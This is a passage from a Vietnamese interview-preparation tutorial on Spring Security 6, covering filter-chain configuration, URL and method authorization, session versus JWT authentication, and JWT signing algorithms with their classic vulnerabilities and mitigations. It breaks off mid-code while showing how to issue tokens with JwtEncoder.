**5. Spring Security 6 không tự lưu context vào session nữa.** Trong 5.x, `SecurityContextPersistenceFilter` tự động lưu `SecurityContext` vào session cuối mỗi request. Từ 6.0, `SecurityContextHolderFilter` chỉ **nạp**, không tự **lưu**. Nếu bạn tự xác thực trong controller (ví dụ endpoint login JSON) cho một ứng dụng dùng session, bạn phải tự gọi `securityContextRepository.saveContext(context, request, response)`. Đây là lỗi thường gặp khi nâng cấp: đăng nhập thành công, nhưng request tiếp theo lại thành anonymous.

> 💡 **Liên hệ .NET**: ASP.NET Core truyền user qua `HttpContext.User` và dùng `AsyncLocal`, thứ tự động "chảy" theo `await` sang continuation ở thread khác. Vì vậy bên .NET bạn hầu như không gặp vấn đề "mất user khi chạy async". Bên Java với `ThreadLocal`, bạn phải tự truyền context.

**Khi phỏng vấn, trả lời gọn như sau:** *"`SecurityContextHolder` mặc định lưu `SecurityContext` trong `ThreadLocal`, hợp với mô hình mỗi request một thread của Servlet. `FilterChainProxy` xoá context sau mỗi request để không rò rỉ danh tính khi thread được dùng lại. Vì là ThreadLocal nên `@Async` hay executor chạy ở thread khác sẽ thấy null; tôi bọc executor bằng `DelegatingSecurityContextAsyncTaskExecutor` hoặc truyền user tường minh, và không dùng `MODE_INHERITABLETHREADLOCAL` với thread pool. WebFlux dùng `ReactiveSecurityContextHolder`. Từ Spring Security 6, context không tự lưu vào session, nên login tự viết phải gọi `saveContext`."*

---

## Phần 4: Cấu hình kiểu mới – Spring Security 6

### 4.1. Bài toán: code cấu hình cũ không còn biên dịch được

Rất nhiều bài hướng dẫn trên mạng (và nhiều dự án cũ) cấu hình Spring Security bằng cách kế thừa `WebSecurityConfigurerAdapter`. Khi nâng cấp lên Spring Boot 3 (Spring Security 6), class này **không còn tồn tại**, và cả file cấu hình phải viết lại. Interviewer rất hay hỏi về sự thay đổi này để xem bạn có cập nhật kiến thức không.

Ý tưởng chung của cách mới: thay vì **kế thừa** một class và override method, bạn **khai báo bean** (`@Bean SecurityFilterChain`) và cấu hình bằng **lambda DSL**. Cách này tự nhiên hơn với Spring (mọi thứ đều là bean), và cho phép có nhiều chain dễ dàng.

### 4.2. Thay đổi lớn so với Spring Security 5 / Boot 2

| Cũ (5.x) | Mới (6.x) |
|---|---|
| `extends WebSecurityConfigurerAdapter` (deprecated từ 5.7, **xoá ở 6.0**) | Khai báo `@Bean SecurityFilterChain` |
| `configure(AuthenticationManagerBuilder)` | Khai báo bean `UserDetailsService`, `PasswordEncoder`, `AuthenticationManager` |
| `configure(WebSecurity)` với `web.ignoring()` | `@Bean WebSecurityCustomizer` (nhưng khuyến nghị dùng `permitAll()` thay vì ignoring) |
| `authorizeRequests()` | `authorizeHttpRequests()` (dựa trên `AuthorizationManager`) |
| `antMatchers()`, `mvcMatchers()`, `regexMatchers()` (xoá ở 6.0) | `requestMatchers()` |
| `@EnableGlobalMethodSecurity(prePostEnabled = true)` | `@EnableMethodSecurity` (pre/post được bật mặc định) |
| Chuỗi `.and()` | Lambda DSL (cách viết không lambda bị deprecated từ 6.1 và bị loại bỏ ở Spring Security 7) |
| `SecurityContextPersistenceFilter` | `SecurityContextHolderFilter` (phải lưu context một cách tường minh) |
| `FilterSecurityInterceptor` | `AuthorizationFilter` |
| `javax.servlet` | `jakarta.servlet` |

Vì sao khuyến nghị `permitAll()` thay vì `web.ignoring()`? `web.ignoring()` khiến request **hoàn toàn bỏ qua** Spring Security: không có security header, không có `SecurityContext`, không có bảo vệ nào. Nó chỉ hợp với tài nguyên tĩnh thuần tuý. Với endpoint động, dùng `permitAll()`: request vẫn đi qua chain (có header, có CSRF nếu cần), chỉ là không yêu cầu đăng nhập.

Ghi chú: Spring Security 7 (đi cùng Spring Boot 4, phát hành cuối 2025) tiếp tục theo hướng này. Nếu bạn đã viết đúng phong cách 6.x với lambda DSL, việc nâng cấp sẽ thuận lợi hơn.

### 4.3. Cấu hình mẫu cho REST API stateless với JWT (resource server)

Đây là cấu hình điển hình cho một REST API nhận JWT từ một authorization server (như Keycloak):

```java
@Configuration
@EnableWebSecurity
@EnableMethodSecurity // bật @PreAuthorize/@PostAuthorize
public class SecurityConfig {

    @Bean
    SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            .csrf(csrf -> csrf.disable()) // API stateless, token trong header → không bị CSRF
            .cors(Customizer.withDefaults()) // dùng bean CorsConfigurationSource
            .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/actuator/health", "/api/auth/**").permitAll()
                .requestMatchers(HttpMethod.GET, "/api/products/**").permitAll()
                .requestMatchers("/api/admin/**").hasRole("ADMIN")        // kiểm tra authority "ROLE_ADMIN"
                .requestMatchers(HttpMethod.POST, "/api/orders/**").hasAuthority("SCOPE_orders.write")
                .anyRequest().authenticated())                               // mặc định: phải đăng nhập (deny by default)
            .oauth2ResourceServer(oauth2 -> oauth2
                .jwt(jwt -> jwt.jwtAuthenticationConverter(jwtAuthConverter())))
            .exceptionHandling(ex -> ex
                .authenticationEntryPoint((req, res, e) -> res.sendError(HttpServletResponse.SC_UNAUTHORIZED))  // 401
                .accessDeniedHandler((req, res, e) -> res.sendError(HttpServletResponse.SC_FORBIDDEN)));        // 403
        return http.build();
    }

    // Map claim "roles" trong JWT thành ROLE_xxx (mặc định Spring chỉ map "scope"/"scp" thành SCOPE_xxx)
    private JwtAuthenticationConverter jwtAuthConverter() {
        JwtGrantedAuthoritiesConverter roles = new JwtGrantedAuthoritiesConverter();
        roles.setAuthoritiesClaimName("roles");
        roles.setAuthorityPrefix("ROLE_");
        JwtAuthenticationConverter converter = new JwtAuthenticationConverter();
        converter.setJwtGrantedAuthoritiesConverter(roles);
        return converter;
    }
}
```

`application.yml`:

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        jwt:
          issuer-uri: https://auth.example.com/realms/shop   # Spring tự lấy jwks_uri qua OIDC discovery
```

Đọc từng khối cấu hình:

1. **`csrf.disable()`**: API nhận token qua header `Authorization`, trình duyệt không tự gửi header này, nên không có nguy cơ CSRF (Phần 9.1).
2. **`cors(...)`**: bật xử lý CORS trong chain, dùng bean `CorsConfigurationSource` (Phần 9.2).
3. **`STATELESS`**: không tạo và không dùng HTTP session để lưu `SecurityContext`. Mỗi request phải tự mang token.
4. **`authorizeHttpRequests`**: các quy tắc phân quyền theo URL, duyệt từ trên xuống, quy tắc đầu tiên khớp được áp dụng. Kết thúc bằng `anyRequest().authenticated()` theo nguyên tắc **deny by default** (mặc định từ chối): mọi thứ không được liệt kê rõ đều phải đăng nhập.
5. **`oauth2ResourceServer().jwt(...)`**: bật `BearerTokenAuthenticationFilter`, verify JWT bằng public key lấy từ `issuer-uri`. Converter tuỳ chỉnh map claim `roles` thành các authority `ROLE_xxx`, vì mặc định Spring chỉ map claim `scope`/`scp` thành `SCOPE_xxx`.
6. **`exceptionHandling`**: tuỳ chỉnh response 401 và 403 (giải thích ngay dưới đây).

#### 401 và 403 được sinh ra ở đâu?

Hai mã này hay bị nhầm:
- **401 Unauthorized** thực chất nghĩa là "**chưa xác thực**": tôi không biết bạn là ai (không có token, token sai hoặc hết hạn).
- **403 Forbidden** nghĩa là "**đã biết bạn là ai, nhưng bạn không có quyền**".

Trong Spring Security, `ExceptionTranslationFilter` là nơi quyết định. Nó bọc các filter phía sau (chủ yếu là `AuthorizationFilter`) trong một khối try/catch:

1. Nếu bắt được **`AuthenticationException`** (lỗi xác thực), nó gọi **`AuthenticationEntryPoint`**. Với API thường trả 401; với web app thường redirect sang trang login.
2. Nếu bắt được **`AccessDeniedException`** (thiếu quyền), nó kiểm tra: user hiện tại có phải anonymous không?
   - Nếu **là anonymous**: coi như chưa đăng nhập, gọi `AuthenticationEntryPoint` (401 hoặc redirect login). Hợp lý vì "bạn chưa đăng nhập" là lý do thật sự.
   - Nếu **đã đăng nhập**: gọi **`AccessDeniedHandler`**, trả 403.

> ⚠️ **Bẫy `@ControllerAdvice`**: `AccessDeniedException` ném từ method security (`@PreAuthorize`) xảy ra bên trong controller/service. Nếu bạn có `@ExceptionHandler(Exception.class)` toàn cục, nó sẽ bắt exception này **trước khi** nó kịp lan về `ExceptionTranslationFilter`, và biến 403 thành 500. Hãy để `AccessDeniedException` và `AuthenticationException` đi qua (ném lại), hoặc xử lý riêng chúng.

### 4.4. Custom filter

Đôi khi bạn cần một cơ chế xác thực riêng, ví dụ đối tác gọi API bằng header `X-API-KEY`:

```java
public class ApiKeyFilter extends OncePerRequestFilter { // đảm bảo chạy một lần mỗi request (kể cả forward/error dispatch)
    @Override
    protected void doFilterInternal(HttpServletRequest req, HttpServletResponse res, FilterChain chain)
            throws ServletException, IOException {
        String key = req.getHeader("X-API-KEY");
        if (key != null && isValid(key)) {
            var auth = UsernamePasswordAuthenticationToken.authenticated("partner", null,
                    List.of(new SimpleGrantedAuthority("ROLE_PARTNER")));
            SecurityContext ctx = SecurityContextHolder.createEmptyContext(); // tạo mới, tránh race condition
            ctx.setAuthentication(auth);
            SecurityContextHolder.setContext(ctx);
        }
        chain.doFilter(req, res); // luôn gọi tiếp, để AuthorizationFilter quyết định
    }
    private boolean isValid(String key) { /* so sánh constant-time với key đã hash */ return false; }
}

// Đăng ký trong SecurityFilterChain:
// http.addFilterBefore(new ApiKeyFilter(), UsernamePasswordAuthenticationFilter.class);
```

Các điểm đáng chú ý:
- Kế thừa **`OncePerRequestFilter`** để đảm bảo filter chỉ chạy một lần cho mỗi request, kể cả khi request được forward nội bộ hoặc đi vào trang lỗi.
- **Tạo `SecurityContext` mới** bằng `createEmptyContext()` thay vì sửa context hiện có, để tránh race condition khi nhiều thread cùng chia sẻ một object context.
- **Luôn gọi `chain.doFilter`**, kể cả khi không có key. Filter này chỉ có nhiệm vụ "nhận diện"; quyết định cho qua hay chặn là việc của `AuthorizationFilter` ở cuối chain.
- **So sánh key bằng thuật toán constant-time** (thời gian so sánh không phụ thuộc vào vị trí ký tự sai đầu tiên), và lưu key ở dạng hash, giống như mật khẩu.

> ⚠️ **Bẫy filter chạy hai lần**: nếu bạn đánh `@Component` lên filter, Spring Boot sẽ **tự đăng ký nó vào servlet container** như một filter thường, đồng thời bạn lại `addFilterBefore` vào security chain. Kết quả là filter chạy hai lần, một lần ở ngoài Spring Security. Tránh bằng cách không đánh `@Component` (tạo bằng `new` trong cấu hình như ví dụ), hoặc tạo `FilterRegistrationBean` cho nó với `setEnabled(false)`.

**Khi phỏng vấn, trả lời gọn như sau:** *"Từ Spring Security 6, `WebSecurityConfigurerAdapter` đã bị xoá; tôi khai báo bean `SecurityFilterChain` với lambda DSL, dùng `authorizeHttpRequests` và `requestMatchers` thay cho `authorizeRequests` và `antMatchers`, `@EnableMethodSecurity` thay cho `@EnableGlobalMethodSecurity`. Với REST API JWT, tôi tắt CSRF, đặt STATELESS, bật `oauth2ResourceServer().jwt()` với `issuer-uri`, và kết thúc quy tắc bằng `anyRequest().authenticated()`. 401 do `AuthenticationEntryPoint` trả khi chưa xác thực, 403 do `AccessDeniedHandler` trả khi đã xác thực nhưng thiếu quyền, cả hai được điều phối bởi `ExceptionTranslationFilter`."*

---

## Phần 5: Authorization – URL & method security

### 5.1. Bài toán: "đã đăng nhập" chưa đủ

Xác thực trả lời câu hỏi "bạn là ai". **Authorization** (phân quyền) trả lời câu hỏi "bạn được làm gì". Có ba mức:
- **Theo URL**: chỉ admin mới được gọi `/api/admin/**`.
- **Theo method nghiệp vụ**: chỉ người có quyền `order:write` mới được gọi `OrderService.cancel()`, bất kể gọi từ REST, message listener hay scheduler.
- **Theo dữ liệu**: user A không được xem đơn hàng của user B, dù cả hai đều có role `USER`.

### 5.2. Role vs Authority

Đây là chỗ rất hay gây lỗi 403 "khó hiểu".

- **`GrantedAuthority`** là một chuỗi bất kỳ, ví dụ `order:write`, `SCOPE_read`.
- **Role** chỉ là một authority có **tiền tố `ROLE_`**, ví dụ `ROLE_ADMIN`.
- **`hasRole("ADMIN")`** tự thêm tiền tố, nên tương đương **`hasAuthority("ROLE_ADMIN")`**.

Lỗi kinh điển: bạn lưu authority là `ADMIN` (không tiền tố) trong DB, rồi cấu hình `hasRole("ADMIN")`. Spring tìm `ROLE_ADMIN`, không thấy, và trả **403** dù user "rõ ràng là admin". Ngược lại, viết `hasRole("ROLE_ADMIN")` thì Spring Security 6 báo lỗi ngay, vì tham số không được bắt đầu bằng `ROLE_`.

- Với OAuth2 resource server, mỗi scope trong token được map thành authority `SCOPE_xxx`, nên kiểm tra bằng `hasAuthority("SCOPE_orders.write")`.
- **Role hierarchy** (phân cấp role) cho phép khai báo "admin có mọi quyền của manager, manager có mọi quyền của user": `RoleHierarchyImpl.fromHierarchy("ROLE_ADMIN > ROLE_MANAGER > ROLE_USER")`. API `fromHierarchy` có từ 6.3; bản cũ dùng `setHierarchy`.

### 5.3. URL-based

- **Quy tắc được duyệt theo thứ tự khai báo**, quy tắc đầu tiên khớp được áp dụng. Vì vậy đặt quy tắc cụ thể trước, quy tắc chung sau, và `anyRequest()` luôn cuối cùng. Ví dụ, nếu bạn viết `requestMatchers("/api/**").permitAll()` trước `requestMatchers("/api/admin/**").hasRole("ADMIN")`, quy tắc admin không bao giờ được dùng tới và ai cũng vào được trang admin.
- **Luôn kết thúc bằng `anyRequest().authenticated()` hoặc `denyAll()`** (deny by default). Endpoint mới thêm mà quên cấu hình sẽ bị chặn, chứ không bị mở.
- **Spring Security 6 áp dụng authorization cho mọi dispatcher type**, kể cả `ERROR` và `FORWARD`. Hệ quả: khi controller ném lỗi và Spring Boot forward sang `/error`, request forward đó cũng bị kiểm tra quyền. Nếu `/error` chưa được cho phép, client nhận 401/403 thay vì thông báo lỗi thật (ví dụ 400 hay 500). Thường thêm `.dispatcherTypeMatchers(DispatcherType.ERROR).permitAll()` hoặc `permitAll()` cho `/error`.

### 5.4. Method security

Bảo vệ ở mức URL là chưa đủ: cùng một method nghiệp vụ có thể được gọi từ REST controller, từ Kafka listener, từ job định kỳ. **Method security** đặt kiểm tra ngay trên method:

```java
@Service
public class OrderService {

    @PreAuthorize("hasRole('ADMIN') or #userId == authentication.name")
    public List<OrderDto> findByUser(String userId) { ... }

    // Kiểm tra sau khi có kết quả: chống IDOR khi chỉ biết owner sau khi load
    @PostAuthorize("returnObject.ownerId == authentication.name or hasRole('ADMIN')")
    public OrderDto findById(Long id) { ... }

    // Gọi bean khác trong SpEL cho logic phức tạp
    @PreAuthorize("@orderSecurity.canEdit(#id, authentication)")
    public void update(Long id, OrderUpdate req) { ... }

    @PostFilter("filterObject.ownerId == authentication.name") // lọc collection trả về (tốn kém nếu lớn)
    public List<OrderDto> all() { ... }
}

@Component("orderSecurity")
class OrderSecurity {
    public boolean canEdit(Long orderId, Authentication auth) { /* query owner */ return true; }
}
```

Giải thích từng annotation:
- **`@PreAuthorize`**: đánh giá biểu thức SpEL **trước khi** gọi method. `#userId` là tham số của method, `authentication` là `Authentication` hiện tại. Ví dụ đầu: admin xem được đơn của bất kỳ ai, user thường chỉ xem được đơn của chính mình.
- **`@PostAuthorize`**: đánh giá **sau khi** method chạy xong, có thể dùng `returnObject` (giá trị trả về). Hữu ích khi chỉ biết chủ sở hữu sau khi đã load dữ liệu. Nếu biểu thức sai, exception được ném và kết quả không được trả về.
- **`@PreAuthorize("@orderSecurity.canEdit(...)")`**: `@tênBean` gọi một bean Spring. Khi logic phân quyền phức tạp, viết thành Java trong bean riêng dễ đọc và dễ test hơn SpEL dài.
- **`@PostFilter`**: lọc collection trả về, chỉ giữ phần tử thoả biểu thức. Cẩn thận: nó lọc **trong bộ nhớ** sau khi đã load hết, nên không thay thế được điều kiện WHERE trong query.

Các điểm cần nắm:

1. **`@EnableMethodSecurity`** bật `@PreAuthorize`, `@PostAuthorize`, `@PreFilter`, `@PostFilter`. Thêm `securedEnabled = true` để dùng `@Secured`, `jsr250Enabled = true` để dùng `@RolesAllowed`.

2. **Method security hoạt động bằng AOP proxy**, nên có **cùng hạn chế với `@Transactional`**: lời gọi nội bộ trong cùng class (**self-invocation**) không bị kiểm tra, method `private` không áp dụng. Xem giải thích chi tiết ở `04-spring-core/02-aop-proxy-transaction.md`, Phần 4.

3. **Tham chiếu tham số bằng tên (`#userId`)** cần thông tin tên tham số lúc biên dịch (cờ `-parameters`; plugin Spring Boot bật sẵn). Spring Framework 6.1 đã bỏ việc suy tên tham số từ debug info (`LocalVariableTableParameterNameDiscoverer`), nên dự án build ngoài Spring Boot phải tự bật `-parameters`.

4. **Dùng cả hai lớp bảo vệ (defense in depth).** URL security bảo vệ endpoint; method security bảo vệ **logic nghiệp vụ**, kể cả khi được gọi từ nhiều entry point. Một senior nên dùng cả hai.

5. **Kiểm tra ownership là phân quyền ở mức dữ liệu.** Lỗ hổng **IDOR** (Insecure Direct Object Reference) xảy ra khi user A đổi URL `/orders/123` thành `/orders/124` và xem được đơn của user B. Role không giải quyết được việc này, vì cả A và B đều có role `USER`. Phải kiểm tra "đơn này có thuộc về người đang gọi không".

**Khi phỏng vấn, trả lời gọn như sau:** *"`hasRole('ADMIN')` tự thêm tiền tố nên tương đương `hasAuthority('ROLE_ADMIN')`; scope OAuth2 được map thành `SCOPE_xxx`. Quy tắc URL được duyệt theo thứ tự, quy tắc cụ thể đặt trước và kết thúc bằng `anyRequest().authenticated()`. Tôi dùng thêm method security với `@PreAuthorize` để bảo vệ logic nghiệp vụ dù được gọi từ đâu, nhưng nó chạy bằng AOP proxy nên self-invocation không được kiểm tra. Và phải kiểm tra ownership để chống IDOR, vì role không phân biệt được dữ liệu của ai."*

---

## Phần 6: Session-based vs Stateless

### 6.1. Bài toán: sau khi đăng nhập, request tiếp theo chứng minh danh tính thế nào?

HTTP là giao thức không trạng thái: mỗi request độc lập, server không tự nhớ request trước là của ai. Sau khi user đăng nhập thành công, mỗi request tiếp theo phải mang theo một thứ gì đó để chứng minh danh tính. Có hai trường phái:

- **Session (stateful)**: server lưu thông tin đăng nhập trong bộ nhớ (hoặc Redis), và đưa cho trình duyệt một **session ID** ngẫu nhiên qua cookie `JSESSIONID`. Request sau gửi kèm cookie, server tra session ID ra user.
- **Token (stateless)**: server đóng gói thông tin user vào một **token có chữ ký** (thường là JWT) và đưa cho client. Request sau gửi kèm token, server chỉ cần **verify chữ ký** là biết user, không cần tra cứu gì.

> 💡 **Hình dung đời thường**: session giống **gửi xe có vé số**: bạn chỉ cầm một tấm vé ghi số, còn thông tin xe nằm trong sổ của bãi. Mất sổ là hết. Token giống **giấy phép lái xe**: mọi thông tin in sẵn trên đó, có dấu đỏ chống giả. Cảnh sát nhìn dấu là tin, không cần gọi về trung tâm. Nhưng nếu giấy phép bị thu hồi mà bạn vẫn cầm bản gốc, cảnh sát ở xa không biết được.

### 6.2. So sánh

| | Session (stateful) | Token (stateless, JWT) |
|---|---|---|
| Trạng thái lưu ở đâu | Server (HttpSession, hoặc Redis qua Spring Session) | Trong token, phía client giữ |
| Gửi kèm bằng | Cookie `JSESSIONID` (HttpOnly) | Header `Authorization: Bearer` (hoặc cookie) |
| Thu hồi / logout | Dễ: xoá session là xong | Khó: token còn hạn vẫn hợp lệ, cần blacklist hoặc thời hạn ngắn |
| Scale ngang | Cần sticky session hoặc session store dùng chung (Redis) | Không cần, mỗi service tự verify chữ ký |
| CSRF | Có nguy cơ (cookie được trình duyệt tự gửi), cần CSRF token | Không có nếu token nằm ở header |
| XSS | Cookie HttpOnly không đọc được bằng JS | Token trong `localStorage` bị đánh cắp nếu có XSS |
| Kích thước request | Nhỏ | Token có thể vài KB |
| Phù hợp | Web app render phía server, BFF | API cho mobile/SPA, microservices, service-to-service |

Ba khác biệt đáng giải thích thêm:
- **Thu hồi**: với session, admin khoá tài khoản thì xoá session, request tiếp theo bị từ chối ngay. Với JWT, token đã phát vẫn hợp lệ tới khi hết hạn, vì server không tra cứu gì cả (Phần 7.5).
- **Scale ngang**: với session lưu trong bộ nhớ, request của cùng user phải luôn vào cùng một server (sticky session), hoặc phải chuyển session sang Redis. Với JWT, mọi server đều verify được bằng public key.
- **CSRF và XSS**: là hai mặt đối lập. Cookie tự gửi nên dính CSRF nhưng có thể đặt HttpOnly để chống XSS đánh cắp. Token trong header thì miễn nhiễm CSRF nhưng nếu lưu ở chỗ JS đọc được thì XSS lấy được.

### 6.3. Cấu hình trong Spring

**`SessionCreationPolicy`** điều khiển việc Spring Security dùng session:
- `ALWAYS`: luôn tạo session.
- `IF_REQUIRED` (mặc định): chỉ tạo khi cần (ví dụ sau khi đăng nhập bằng form).
- `NEVER`: không tự tạo, nhưng dùng nếu session đã tồn tại (do phần khác của ứng dụng tạo).
- `STATELESS`: không tạo và không dùng session để lưu `SecurityContext`. Dùng cho API JWT.

**Session fixation**: là kiểu tấn công mà kẻ xấu "gài" sẵn một session ID cho nạn nhân (ví dụ qua link), đợi nạn nhân đăng nhập bằng session đó, rồi dùng chính session ID đó để vào tài khoản. Spring Security mặc định **đổi session ID ngay sau khi đăng nhập** (`changeSessionId`), nên session ID bị gài trở nên vô dụng.

### 6.4. Xu hướng hiện nay cho SPA: BFF

Với SPA (React, Angular) gọi API, cách phổ biến từng là lưu JWT trong `localStorage`. Nhưng như bảng trên, cách này dễ bị XSS đánh cắp token. Xu hướng hiện nay là **BFF (Backend for Frontend)**:

```
Browser (SPA) ──session cookie HttpOnly, SameSite──► BFF ──Bearer access token──► API
                                                      │
                                                      └─ giữ OAuth2 token phía server
```

SPA chỉ nói chuyện với BFF bằng **session cookie HttpOnly + SameSite** (JS không đọc được). BFF giữ access token và refresh token OAuth2 phía server, và đính token khi gọi API phía sau. **Token không bao giờ nằm trong trình duyệt.**

**Khi phỏng vấn, trả lời gọn như sau:** *"Session lưu trạng thái ở server, client chỉ giữ session ID trong cookie: thu hồi dễ nhưng cần session store chung khi scale và phải chống CSRF. Token như JWT tự chứa thông tin và chữ ký, server chỉ verify nên scale dễ, không dính CSRF nếu để ở header, nhưng khó thu hồi và dễ bị XSS đánh cắp nếu lưu trong localStorage. API cho mobile và microservices tôi dùng JWT với STATELESS; web render phía server dùng session. Với SPA, tôi ưu tiên mô hình BFF: trình duyệt dùng cookie HttpOnly, token nằm ở server. Spring Security mặc định đổi session ID sau đăng nhập để chống session fixation."*

---

## Phần 7: JWT

### 7.1. Bài toán: token tự chứng minh được mình là thật

Nếu token chỉ là một chuỗi ngẫu nhiên (như session ID), mỗi service nhận token đều phải hỏi lại server phát hành "token này của ai?". Với 10 microservice, mỗi request đều kéo theo một lần tra cứu. **JWT (JSON Web Token)** giải quyết bằng cách đưa thông tin user **vào ngay trong token**, kèm **chữ ký số**: service nào có khoá verify là tự kiểm tra được token có thật và chưa bị sửa không, không cần hỏi ai.

### 7.2. Cấu trúc

JWT gồm ba phần, nối với nhau bằng dấu chấm, mỗi phần được mã hoá **base64url** (một biến thể base64 an toàn khi đặt trong URL):

```
eyJhbGciOiJSUzI1NiIsImtpZCI6ImtleS0xIn0 . eyJzdWIiOiJ1MTIzIiwiZXhwIjoxNzAwMDAwMDAwfQ . <signature>
└────────── header (base64url) ──────┘   └──────────── payload (base64url) ────────┘   └─ chữ ký ─┘

header:  { "alg": "RS256", "typ": "JWT", "kid": "key-1" }
payload: { "iss": "https://auth.example.com", "sub": "u123", "aud": "orders-api",
           "exp": 1700000000, "iat": 1699999100, "nbf": 1699999100, "jti": "a1b2...",
           "scope": "orders.read orders.write", "roles": ["USER"] }
signature = Sign(base64url(header) + "." + base64url(payload), key)
```

1. **Header**: cho biết thuật toán ký (`alg`), loại token (`typ`), và `kid` (key ID, cho biết khoá nào đã được dùng để ký, quan trọng khi có nhiều khoá).
2. **Payload**: chứa các **claim**, tức các mẩu thông tin về user và về chính token.
3. **Signature**: chữ ký trên header và payload. Ai sửa dù một ký tự trong header hoặc payload, chữ ký sẽ không còn khớp.

**Các claim chuẩn (RFC 7519):**
- `iss` (issuer): ai phát hành token.
- `sub` (subject): token nói về ai, thường là user ID.
- `aud` (audience): token dành cho service nào.
- `exp` (expiration): thời điểm hết hạn.
- `nbf` (not before): token chưa có hiệu lực trước thời điểm này.
- `iat` (issued at): thời điểm phát hành.
- `jti` (JWT ID): định danh duy nhất của token, dùng cho blacklist.

> ⚠️ **JWT chỉ được ký, KHÔNG được mã hoá.** Ai cầm token cũng decode được payload bằng base64 (thử dán vào jwt.io là thấy). Chữ ký chỉ đảm bảo **không ai sửa được**, chứ không đảm bảo **không ai đọc được**. Vì vậy **không bao giờ đặt dữ liệu nhạy cảm** (mật khẩu, số thẻ, thông tin cá nhân) vào payload. Nếu cần mã hoá nội dung, dùng **JWE** (JSON Web Encryption). Nói chính xác, loại JWT có chữ ký mà ta hay dùng gọi là **JWS** (JSON Web Signature).

**Khi verify JWT, phải kiểm tra đủ:**
1. Chữ ký hợp lệ.
2. `exp` và `nbf` (cho phép lệch đồng hồ nhỏ giữa các server, gọi là clock skew).
3. `iss` đúng là authorization server mình tin.
4. `aud` đúng là service của mình.
5. Thuật toán trong header nằm trong danh sách cho phép (whitelist).

### 7.3. HS256 vs RS256 / ES256

Có hai họ thuật toán ký:

**HS256 (HMAC + SHA-256)** là thuật toán **đối xứng**: dùng **cùng một secret** để ký và để verify. Hệ quả quan trọng: ai verify được thì cũng **ký được**. Nếu 10 microservice cần verify token, cả 10 phải giữ secret, và chỉ cần một service bị lộ, kẻ tấn công có thể tự phát hành token giả cho toàn hệ thống.

**RS256 (RSA) / ES256 (ECDSA)** là thuật toán **bất đối xứng**: **private key** dùng để ký, chỉ authorization server giữ; **public key** dùng để verify, công khai cho mọi người. Các service chỉ cần public key, và có public key cũng không ký được token. Public key được phát hành qua **JWKS endpoint** (JSON Web Key Set, thường ở `/.well-known/jwks.json`).

> 💡 **Hình dung đời thường**: HS256 giống **mật khẩu chung của một nhóm chat**: ai biết mật khẩu thì vừa đọc được vừa gửi tin nhân danh nhóm. RS256 giống **con dấu và mẫu dấu**: chỉ giám đốc giữ con dấu (private key), còn mẫu dấu (public key) gửi cho mọi đối tác để đối chiếu. Đối tác kiểm tra được con dấu thật hay giả, nhưng không tự đóng dấu được.

| | HS256 (HMAC + SHA-256) | RS256 (RSA) / ES256 (ECDSA) |
|---|---|---|
| Khoá | Một secret dùng chung để ký **và** verify | Private key để ký, public key để verify |
| Ai verify được | Ai có secret, và người đó cũng **ký** được | Bất kỳ ai có public key, nhưng không ký được |
| Phân phối khoá | Phải chia sẻ secret cho mọi service, rủi ro lộ cao | Public key công khai qua **JWKS endpoint** (`/.well-known/jwks.json`) |
| Đổi khoá (rotation) | Khó, phải đổi đồng thời ở mọi nơi | Dễ: `kid` trong header chọn khoá, khoá mới được publish song song |
| Tốc độ / kích thước | Nhanh, chữ ký nhỏ | RSA ký chậm hơn và chữ ký lớn; ES256 chữ ký nhỏ |
| Dùng khi | Một service vừa phát hành vừa verify (monolith) | Authorization server tách riêng, nhiều resource server, microservices |

Nếu dùng HS256, secret phải đủ dài (ít nhất 256 bit ngẫu nhiên). Không dùng chuỗi kiểu `"secret"` hay `"mySecretKey"`.

#### Các lỗ hổng kinh điển

1. **`alg: none`**: một số thư viện cũ chấp nhận token có header `"alg": "none"` và không có chữ ký, tức kẻ tấn công tự viết payload tuỳ ý. Phòng: luôn whitelist thuật toán khi verify.

2. **Algorithm confusion**: đây là lỗ hổng tinh vi hơn. Từng bước:
   - Server dùng RS256, cấu hình "key" để verify là public key RSA.
   - Kẻ tấn công lấy public key (vốn công khai), đổi header token thành `"alg": "HS256"`, rồi ký token bằng HMAC với **public key đó làm secret**.
   - Một thư viện "ngây thơ" đọc `alg` từ header, thấy HS256, lấy "key" đã cấu hình (chính là public key) làm secret HMAC để verify. Chữ ký khớp, token giả được chấp nhận.
   - Phòng: **cố định thuật toán** phía server khi verify, không tin giá trị `alg` trong header.

3. **Không kiểm tra `aud`**: token phát cho service A (ví dụ service gửi email) lại dùng được để gọi service B (service thanh toán). Mỗi service phải kiểm tra `aud` là chính nó.

4. **`kid` / `jku` do kẻ tấn công kiểm soát**: header JWT có thể chứa `jku` (URL tới bộ khoá). Nếu server tải khoá từ URL trong token, kẻ tấn công trỏ tới khoá của chính họ, hoặc lợi dụng để server gọi vào mạng nội bộ (SSRF). `kid` nếu được dùng trực tiếp trong câu truy vấn hay đường dẫn file có thể dẫn tới injection. Phòng: chỉ lấy khoá từ nguồn cấu hình sẵn.

### 7.4. Phát hành JWT trong Spring (dùng Nimbus qua `JwtEncoder`)

Spring Security có sẵn `JwtEncoder`/`JwtDecoder` (dựa trên thư viện Nimbus) để ký và verify JWT:

```java
@Configuration
public class JwtConfig {

    // Demo: sinh RSA key lúc khởi động. Production: nạp từ keystore/Vault/KMS và hỗ trợ rotation.
    @Bean
    KeyPair rsaKeyPair() throws NoSuchAlgorithmException {
        KeyPairGenerator gen = KeyPairGenerator.getInstance("RSA");
        gen.initialize(2048);
        return gen.generateKeyPair();
    }

    @Bean
    JwtEncoder jwtEncoder(KeyPair kp) {
        RSAKey rsaKey = new RSAKey.Builder((RSAPublicKey) kp.getPublic())
                .privateKey((RSAPrivateKey) kp.getPrivate())
                .keyID("key-1")
                .build();
        return new NimbusJwtEncoder(new ImmutableJWKSet<>(new JWKSet(rsaKey)));
    }

    @Bean
    JwtDecoder jwtDecoder(KeyPair kp) {
        return NimbusJwtDecoder.withPublicKey((RSAPublicKey) kp.getPublic()).build(); // mặc định chỉ RS256, kiểm tra exp/nbf
    }
}

@Service
@RequiredArgsConstructor
public class TokenService {
    private final JwtEncoder encoder;

    public String createAccessToken(Authentication auth) {
        Instant now = Instant.now();
        JwtClaimsSet claims = JwtClaimsSet.builder()
                .issuer("https://api.example.com")
                .subject(auth.getName())
                .audience(List.of("orders-api"))
                .issuedAt(now)
